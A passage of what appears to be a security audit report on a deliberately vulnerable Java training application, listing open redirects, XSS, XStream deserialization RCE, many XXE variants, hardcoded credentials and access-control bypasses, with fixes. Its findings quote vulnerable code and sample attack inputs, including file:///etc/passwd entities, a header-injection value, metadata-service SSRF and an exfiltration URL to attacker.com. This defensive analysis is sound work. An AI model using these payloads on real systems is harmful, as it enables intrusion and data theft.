response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is set as the `Location` header value with no validation. A request like `/urlRedirect/setHeader?url=https://attacker.com` makes the server return `301` with `Location: https://attacker.com`, sending victims to an external site under the guise of the trusted application. Setting headers from unvalidated user input in this way is also a classic header-injection sink if the container does not strip CRLF sequences, potentially allowing arbitrary header injection (e.g., `url=%0d%0aSet-Cookie:session=...` depending on the servlet container).

### [HIGH] Open Redirect via `sendRedirect` with user-controlled input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:55-56`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` parameter is passed directly to `HttpServletResponse.sendRedirect()` with no validation against a whitelist (unlike the secured `sendRedirect/sec` endpoint below). An attacker can abuse `/urlRedirect/sendRedirect?url=https://evil.example.com` to redirect users to malicious sites, enabling phishing campaigns that appear to come from the legitimate application and potentially bypassing referer-based or URL-based security checks.

### [MEDIUM] Server-side forward to attacker-controlled path can bypass access controls
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:67-70`
- **CWE**: CWE-862
- **Evidence**:
```java
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
```
- **Explanation**: The forward target is fully attacker-controlled. Security filters (e.g., Spring Security, custom auth filters) typically evaluate the *original* request URI, not the forwarded target, so a request to a public endpoint such as `/urlRedirect/forward?url=/admin/sensitive` executes the internal/admin resource with the security checks of the original request only. An attacker can also forward to internal-only paths (e.g., resources under `/WEB-INF/` or actuator/management endpoints) that are otherwise unreachable directly, resulting in an authentication/authorization bypass and internal resource exposure.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned directly in the HTTP response body with no output encoding. Since the controller returns a raw `String` via `@ResponseBody`, an attacker can craft a URL such as `/xss/reflect?xss=<script>alert(document.cookie)</script>` that executes arbitrary JavaScript in the victim's browser when visited. Impact includes session hijacking, credential theft, and defacement, with no authentication or CSRF protection preventing delivery of the malicious link to a victim.

### [HIGH] Stored XSS via attacker-controlled cookie echoed back without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-44, 57-58`
- **CWE**: CWE-79
- **Evidence**:
```
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
```
```
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `/xss/stored/store` endpoint stores an arbitrary attacker-supplied value in the `xss` cookie, and the `/xss/stored/show` endpoint returns the cookie value verbatim in the response body with no output encoding. An attacker can inject a payload via `/xss/stored/store?xss=<script>alert(1)</script>`, causing the payload to persist in the victim's cookie and execute whenever the victim visits `/xss/stored/show`. Because the payload is stored client-side (in the cookie) and re-rendered on a separate request, this behaves as a stored XSS: the attacker can deliver the store link to a victim (or set the cookie via a subdomain/related-site vector) and achieve persistent script execution, session theft, and account compromise.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502
- **Evidence**:
```java
String xml = WebUtils.getRequestBody(request);
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body (`/xstream`, POST) using XStream configured with `AnyTypePermission.ANY`, which disables XStream's security framework entirely and allows arbitrary classes to be instantiated during unmarshalling. An attacker can submit a crafted XML payload containing known XStream gadget chains (e.g., `java.lang.ProcessBuilder`, dynamic-proxy-based chains such as those abusing `EventHandler`, `Comparable`/`SortedSet` proxy gadgets, or `ImageIO`/JNDI gadgets depending on the classpath) to achieve remote code execution on the server. Because `AnyTypePermission.ANY` is explicitly granted, this is exploitable even on patched XStream versions where the default type blacklist would otherwise block the gadgets, and the unauthenticated endpoint makes the impact full unauthenticated RCE. The fix is to remove `AnyTypePermission.ANY` and instead whitelist only the concrete types the application needs (`xstream.allowTypesByWildcard(...)`), and upgrade XStream to a version ≥ 1.4.19 with the security framework enabled by default.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XML External Entity (XXE) injection in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. An attacker POSTs an XML payload with a malicious DTD (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL for SSRF) to `/xxe/xmlReader/vuln`. External entities are parsed server-side, allowing arbitrary local file read (limited by error-based/oob channels), internal network SSRF, and potential denial of service via entity expansion ("billion laughs"). No doctype-disabling or entity-resolution hardening is applied.

### [HIGH] XML External Entity (XXE) injection in SAXBuilder (JDOM2) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration enables external entity resolution. An attacker POSTs XML with an external entity DTD to `/xxe/SAXBuilder/vuln`, causing the server to fetch attacker-controlled URIs — local file disclosure, SSRF against internal services, or DoS via recursive entity expansion. No `disallow-doctype-decl` feature is set (contrast with the `/sec` variant).

### [HIGH] XML External Entity (XXE) injection in SAXReader (dom4j) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: dom4j's `SAXReader` with default settings resolves external entities. An attacker POSTs XML containing a DTD with external entities to `/xxe/SAXReader/vuln`, resulting in local file read, SSRF to internal network hosts, and entity-expansion DoS. No security features are configured on the reader.

### [HIGH] XML External Entity (XXE) injection in SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory.newInstance()` defaults do not disable external entities or DTDs. An attacker sends a crafted XML document with external entity declarations to `/xxe/SAXParser/vuln`; the parser resolves them, enabling arbitrary file read (`file://`), SSRF (`http://` to internal metadata services such as 169.254.169.254), and billion-laughs DoS.

### [HIGH] XML External Entity (XXE) injection in Digester (Apache Commons Digester) endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Commons Digester wraps a default SAX parser without disabling DTDs or external entities. An attacker POSTs entity-laden XML to `/xxe/Digester/vuln`; the underlying parser fetches external entities, giving local file disclosure, internal SSRF, and entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection in DocumentBuilder endpoint with response echo
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: The default `DocumentBuilderFactory` resolves external entities, and this endpoint additionally reflects parsed node values back to the client (lines 245–255 `buf.append(... node.getTextContent())` and `return buf.toString()`). An attacker defines an entity such as `<!ENTITY xxe SYSTEM "file:///etc/passwd">` inside a node and receives the file contents directly in the HTTP response — a trivially exploitable, non-blind XXE enabling arbitrary file read and internal SSRF.

### [HIGH] XInclude injection (XXE variant) in DocumentBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
StringReader sr = new StringReader(body);
InputSource is = new InputSource(sr);
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude processing is explicitly enabled without hardening. An attacker POSTs XML containing `<xi:include href="file:///etc/passwd" parse="text"/>` (with the XInclude namespace) to `/xxe/DocumentBuilder/xinclude/vuln`. The parser resolves the include server-side, allowing arbitrary local file read and internal SSRF, independent of DTD entity restrictions.

### [HIGH] XML External Entity (XXE) injection in XMLReader-via-SAXParser endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The `XMLReader` obtained from an unconfigured `SAXParserFactory` has external entity resolution enabled. An attacker POSTs XML with external entity declarations to `/xxe/XMLReader/vuln`, achieving local file read, SSRF against internal services, and entity-expansion DoS.

### [HIGH] XML External Entity (XXE) injection in dom4j DocumentHelper endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` parses XML with external entities enabled (safe only on dom4j ≥ 2.1.1, per the code's own comment; on vulnerable dom4j versions this is exploitable). An attacker POSTs XML with a DTD declaring external entities to `/xxe/DocumentHelper/vuln`, causing the server to fetch `file://` or `http://` URIs — local file disclosure, SSRF, and DoS. The exploitability depends on the dom4j dependency version, which is not hardened here.

### [HIGH] XML External Entity (XXE) injection in Spring Data XMLBeam projection (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
    try {
        logger.info(user.toString());
        return ResponseEntity.ok(String.format("hello, %s!", user.getUserName()));
```
- **Explanation**: When the `Content-Type` is `application/xml`, Spring Data's `@ProjectedPayload` (XMLBeam) unmarshals the request body with an XML parser that does not disable external entities. This is CVE-2018-1259. An attacker sends an XML payload with an external entity for `//userName` to `/xxe/xmlbeam/vuln`; the resolved file content or internal URL response is reflected back in the `"hello, %s!"` response, enabling direct (non-blind) arbitrary file read and SSRF against internal services.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) Injection in XLSX parsing
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and parses it directly with `XSSFWorkbook` without disabling external entity resolution. An XLSX file is a ZIP archive of XML documents (e.g., `[Content_Types].xml`, `.rels`, shared strings), and vulnerable POI versions (≤ 3.14 for the XXE issue per the code's own comments) parse these XML parts with external entity resolution enabled. An attacker crafts an XLSX whose internal XML contains a DTD with an external entity (e.g., referencing `file:///etc/passwd`, internal `http://` URLs, or an out-of-band exfiltration endpoint such as `http://attacker.com/?data=...`). When the server parses the workbook, POI resolves the entities, allowing the attacker to read arbitrary local files (which can be exfiltrated out-of-band through the entity request), perform SSRF against internal services, or trigger a denial-of-service via entity expansion ("billion laughs"). No authentication/authorization checks are present on the endpoint, so any user able to reach `/ooxml/readxlsx` can exploit it. Remediation: upgrade `poi-ooxml` to ≥ 3.15 (which disables external entity processing) and/or parse with `ZipSecureFile`/hardened XML parser settings that prohibit DTDs and external entities.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) Injection via Malicious XLSX Upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```java
@PostMapping("/readxlsx")
public void xllx_streamer_xxe(MultipartFile file) throws IOException {
    StreamingReader.builder().open(file.getInputStream());
}
```
- **Explanation**: The endpoint passes a user-controlled multipart upload directly to `xlsx-streamer`'s `StreamingReader.open()`. Versions of `com.monitorjbl:xlsx-streamer` prior to 2.1.0 parse the embedded OOXML parts (e.g., `xl/workbook.xml`) with an `XMLReader`/`SAXParser` that does not disable DTD processing or external entity resolution. An attacker crafts a malicious `.xlsx` (a ZIP archive) whose `xl/workbook.xml` contains a DOCTYPE with an external entity, e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or an `http://` URL, and uploads it to `/xlsx-streamer/readxlsx`. During parsing the external entity is resolved, allowing arbitrary local file read (exfiltratable via out-of-band XXE since the attacker can point the entity at their own server and exfiltrate file contents through HTTP requests), internal network SSRF/port scanning from the server's position, and potential DoS (e.g., billion laughs entity expansion). The fix noted in the code comments is to upgrade `xlsx-streamer` to 2.1.0+, which hardens the underlying XML parser against XXE.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded plaintext credentials in in-memory authentication
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:112-114`
- **CWE**: CWE-798
- **Evidence**:
```java
auth
        .inMemoryAuthentication()
        .withUser("joychou").password("joychou123").roles("USER").and()
        .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Valid usernames and passwords are hardcoded in the source. Anyone who obtains the code (or a decompiled artifact) gains two working accounts, including the `admin` account with the `ADMIN` role. Since passwords are also weak dictionary values, the accounts are trivially compromised via guessing. Credentials must be externalized (environment/secrets manager) and stored using a `PasswordEncoder` (e.g., `DelegatingPasswordEncoder` with bcrypt) instead of plaintext.

### [HIGH] Blacklisted-path access control bypass via newline in request (CVE-2022-22978 pattern)
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:79`
- **CWE**: CWE-863
- **Evidence**:
```java
// CVE-2022-22978漏洞代码
.regexMatchers("/black_path.*").denyAll()    // 如果正则匹配到/black_path，则forbidden
```
- **Explanation**: `RegexRequestMatcher` uses `matches()` on the request path with the pattern `/black_path.*`. Because the pattern is not compiled with `DOTALL` and `.` does not match `\n`, a request whose path contains a newline character (e.g., `/black_path%0A` or `/black_path\n` in the raw request line, which servlet containers may accept) fails the regex match. The request then falls through to `.anyRequest().authenticated()`, so instead of being denied with 403, the blacklisted path is served to any authenticated (low-privilege) user. This defeats the deny-all access control on the protected path — a broken access control / authorization bypass.

### [MEDIUM] CSRF protection can be globally disabled and only covers configured HTTP methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:45-57`
- **CWE**: CWE-352
- **Evidence**:
```java
@Value("${joychou.security.csrf.enabled}")
private Boolean csrfEnabled = false;
...
@Override
public boolean matches(HttpServletRequest request) {
    HashSet<String> allowedMethods = new HashSet<>(Arrays.asList(csrfMethod));
    // return false表示不校验csrf
    if (!csrfEnabled) {
        return false;
    }
    return allowedMethods.contains(request.getMethod());
}
```
- **Explanation**: The custom matcher returns `false` for every request whenever the `joychou.security.csrf.enabled` flag is off (the field itself defaults to `false`), which silently disables all CSRF protection application-wide while the Spring Security CSRF setup remains in place, giving a false sense of protection. Even when enabled, only the methods listed in `joychou.security.csrf.method` (defaulting to `POST`) are ever validated — state-changing `PUT`/`DELETE`/`PATCH` requests bypass CSRF validation entirely, allowing an attacker to forge state-changing requests on behalf of an authenticated victim. CSRF enforcement should not be runtime-toggleable per method list; the standard method matcher (`CacheControlHeadersWriter`/`HttpMethod`-based non-GET matching) should be used.

_No further vulnerabilities found._

## src/main/resources/logback-online.xml

### [LOW] Insecure configuration: JMX configurator enabled exposes logback control through JMX
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-16
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers Logback MBeans in the platform MBean server, allowing logging configuration (logger levels, appending behavior, and even scanner-based reloading) to be modified at runtime via JMX. If the application is run with a JMX remote connector (a very common production setup, especially with `com.sun.management.jmxremote.authenticate=false` or weak credentials), an attacker with network access to the JMX port can alter the logging configuration — e.g., disable audit/error logging to cover their tracks, or flood logs to fill disk. This is a concrete insecure-configuration weakness in the shipped production ("online") logging config rather than a code-quality issue; remove the element if JMX-based reconfiguration is not explicitly required.
